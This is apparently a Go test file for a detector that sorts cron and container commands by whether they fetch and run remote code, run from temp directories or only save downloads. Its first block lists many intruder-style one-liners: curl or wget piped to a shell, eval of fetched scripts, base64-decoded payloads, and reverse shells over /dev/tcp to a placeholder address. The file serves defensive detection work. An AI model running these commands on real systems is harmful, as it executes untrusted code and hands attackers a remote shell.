// SPDX-License-Identifier: AGPL-3.0-only

package fetch

import "testing"

func TestWhatACommandDoesWithADownload(t *testing.T) {
	for line, want := range map[string]string{
		// What intruders leave in crontabs (the addresses are examples).
		"wget -q -O - http://203.0.113.9/unk.sh | sh > /dev/null 2>&1":                                  Runs,
		"curl -fsSL http://203.0.113.9/x.sh | bash":                                                     Runs,
		"(curl -s http://203.0.113.9/ldr.sh || wget -q -O- http://203.0.113.9/ldr.sh) | bash":           Runs,
		"curl -s http://203.0.113.9/a|sudo -u root bash -s -- x":                                        Runs,
		"curl http://203.0.113.9/xm.sh -o /root/.x; sh /root/.x":                                        Runs,
		"cd /tmp; wget http://203.0.113.9/m; chmod 777 m; ./m":                                          Runs,
		"cd /opt && wget -q http://203.0.113.9/m.tar.gz -O m && chmod +x m && ./m":                      Runs,
		"wget http://203.0.113.9/x.sh -P /tmp; bash /tmp/x.sh":                                          Runs,
		`bash -c "$(curl -fsSL http://203.0.113.9/x.sh)"`:                                               Runs,
		`dash -c "$(wget -qO- http://203.0.113.9/x)" >/dev/null`:                                        Runs,
		"source <(curl -s http://203.0.113.9/x)":                                                        Runs,
		". <(curl -s http://203.0.113.9/x)":                                                             Runs,
		"bash <(wget -qO- http://203.0.113.9/x)":                                                        Runs,
		`eval "$(curl -s http://203.0.113.9/x)"`:                                                        Runs,
		"eval `curl -s http://203.0.113.9/x`":                                                           Runs,
		"$(curl -s http://203.0.113.9/x)":                                                               Runs,
		"echo Y3VybCB4 | base64 -d | bash":                                                              Runs,
		"echo Y3VybCB4|base64 --decode|sh":                                                              Runs,
		"bash -c 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1'":                                           Runs,
		"sh -i >& /dev/udp/203.0.113.9/53 0>&1":                                                         Runs,
		"curl -s http://203.0.113.9/x.py | python3":                                                     Runs,
		"curl -s http://203.0.113.9/x.py | python3 -":                                                   Runs,
		`python3 -c "import urllib.request as u; exec(u.urlopen('http://203.0.113.9/x').read())"`:       Runs,
		`python -c 'import base64;exec(base64.b64decode("aW1wb3J0"))'`:                                  Runs,
		`su - www-data -c "curl -s http://203.0.113.9/x | sh"`:                                          Runs,
		`su -s /bin/sh -c 'curl -s http://203.0.113.9/x | sh' nobody`:                                   Runs,
		"flock -n /var/lock/x -c 'curl -s http://203.0.113.9/x | sh'":                                   Runs,
		"if true; then curl -s http://203.0.113.9/x | sh; fi":                                           Runs,
		"curl -s http://203.0.113.9/x | tee /var/log/x | sh":                                            Runs,
		"wget http://203.0.113.9/run.sh; sh run.sh":                                                     Runs,
		"wget http://203.0.113.9/a/run.sh?x=1 && nohup sh run.sh &":                                     Runs,
		"/tmp/.X25-unix/.rsync/c/aptitude >/dev/null 2>&1":                                              Temp,
		"nohup /dev/shm/kdevtmpfsi &":                                                                   Temp,
		"perl /tmp/x.pl":                                                                                Temp,
		"/bin/sh /var/tmp/.b/run":                                                                       Temp,
		"cd /dev/shm && ./x":                                                                            Temp,
		"nice -n 19 /tmp/../tmp/x":                                                                      Temp,
		"bash -c '/tmp/x &'":                                                                            Temp,
		"curl -s https://api.example.com/rates | jq . > /var/www/rates.json":                            Saves,
		"wget -q https://example.com/geo.mmdb -O /usr/share/GeoIP/geo.mmdb":                             Saves,
		"wget -q https://example.com/geo.mmdb -P /usr/share/GeoIP":                                      Saves,
		"wget -q https://example.com/geo.mmdb":                                                          Saves,
		"wget -qO- https://example.com/list.txt | grep -v '#' > /etc/list":                              Saves,
		"curl -sSLo /usr/local/bin/tool https://example.com/tool && chmod +x /usr/local/bin/tool":       Saves,
		"curl -sO https://example.com/geo.mmdb":                                                         Saves,
		"curl https://example.com/list > /etc/list":                                                     Saves,
		"/usr/bin/curl --silent --output=/etc/blocklist https://example.com/x && nft -f /etc/blocklist": Saves,
		"curl -s https://example.com/x | gunzip > /srv/x":                                               Saves,
		"bash -c 'curl -s https://example.com/x -o /srv/x'":                                             Saves,

		// What ordinary servers have.
		"":  "",
		"#": "",
		"curl -fsS -m 10 --retry 5 -o /dev/null https://hc-ping.com/5d2b":                                         "",
		"curl -fsS -m 10 --retry 5 https://hc-ping.com/5d2b > /dev/null":                                          "",
		"/usr/local/bin/backup.sh && curl -fsS https://hc-ping.com/5d2b >/dev/null 2>&1":                          "",
		"wget -q -O - https://example.com/wp-cron.php?doing_wp_cron >/dev/null 2>&1":                              "",
		"wget -qO /dev/null https://example.com/cron.php":                                                         "",
		"wget -q --spider https://example.com/cron.php":                                                           "",
		"/usr/bin/wget -O /dev/null -o /dev/null https://example.com/cron.php":                                    "",
		"curl --silent https://example.com/cron.php":                                                              "",
		`certbot renew --quiet --post-hook "systemctl reload nginx"`:                                              "",
		"test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )":                             "",
		"[ -x /usr/lib/php/sessionclean ] && if [ ! -d /run/systemd/system ]; then /usr/lib/php/sessionclean; fi": "",
		"cd /var/www/app && php artisan schedule:run >> /dev/null 2>&1":                                           "",
		"pg_dump app | gzip > /backup/app.gz":                                                                     "",
		"flock -n /tmp/backup.lock /usr/local/bin/backup.sh":                                                      "",
		"/usr/bin/flock -w 0 /tmp/x.lock -c 'php /srv/app/cron.php'":                                              "",
		"find /tmp -mtime +7 -delete":                                                                             "",
		"tar czf /tmp/b.tgz /srv && aws s3 cp /tmp/b.tgz s3://bucket/ && rm /tmp/b.tgz":                           "",
		"python3 /opt/app/job.py --out /tmp/x":                                                                    "",
		"curl -s https://example.com/health | grep -q ok || systemctl restart app":                                "",
		`curl -s http://localhost/metrics | python3 -c "import sys, json; print(json.load(sys.stdin)['a'])"`:      "",
		"curl -s https://example.com/x | python3 /opt/parse.py":                                                   "",
		"curl -s https://example.com/x | php /opt/parse.php":                                                      "",
		"cat /etc/x | sh":             "",
		"rsync -a /srv/ backup:/srv/": "",
		". /etc/profile; /srv/run.sh": "",
		"source /srv/venv/bin/activate && python manage.py clearsessions":          "",
		"bash -lc 'cd /srv/app && bundle exec rake x'":                             "",
		"TMPDIR=/var/tmp /usr/bin/job":                                             "",
		"echo hi > /tmp/last-run":                                                  "",
		`sh -c "$(cat /etc/x)"`:                                                    "",
		`bash -c "IP=$(curl -s https://ifconfig.example); /usr/local/bin/dns $IP"`: "",
		"IP=$(curl -s https://ifconfig.example) && /usr/local/bin/dns $IP":         "",
		`curl -fsS "https://hc-ping.com/$(hostname)"`:                              "",
		`curl -s -X POST -d "$(date)" https://example.com/hook`:                    "",
		`eval "$(ssh-agent)"; ssh-add`:                                             "",
		"echo c2VjcmV0 | base64 -d > /etc/x":                                       "",
		"openssl rand -base64 32 > /etc/x":                                         "",
		"diff <(curl -s https://a.example) <(curl -s https://b.example)":           "",
		"python3 -m app.job":                                                       "",
		`python3 -c "import app; app.run()"`:                                       "",
		"0anacron":                                                                 "",
		"/usr/lib/apt/apt.systemd.daily":                                           "",
		"command -v debian-sa1 > /dev/null && debian-sa1 1 1":                      "",
		"test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron": "",
	} {
		if got := Command(line); got != want {
			t.Errorf("%q: %q, want %q", line, got, want)
		}
	}
}

func TestAContainersOwnCommand(t *testing.T) {
	for _, c := range []struct {
		args []string
		want string
	}{
		{[]string{"/bin/sh", "-c", "curl -s http://203.0.113.9/x | sh"}, Runs},
		{[]string{"sh", "-ec", "apk add curl; curl -s http://203.0.113.9/x | sh"}, Runs},
		{[]string{"/tmp/x"}, Temp},
		{[]string{"python", "manage.py", "clearsessions"}, ""},
		{[]string{"curl", "-fsS", "https://example.com/cron"}, ""},
		{[]string{"/bin/sh", "-c", "date; echo hello | base64"}, ""},
		{nil, ""},
	} {
		if got := Args(c.args); got != c.want {
			t.Errorf("%q: %q, want %q", c.args, got, c.want)
		}
	}
}

func FuzzCommand(f *testing.F) {
	for _, s := range []string{"a|b", "$(($((", "`", "bash <(", `"$(curl x)"`, "x 2>", "\\", "a > b & c <<EOF"} {
		f.Add(s)
	}
	f.Fuzz(func(_ *testing.T, s string) { Command(s) })
}
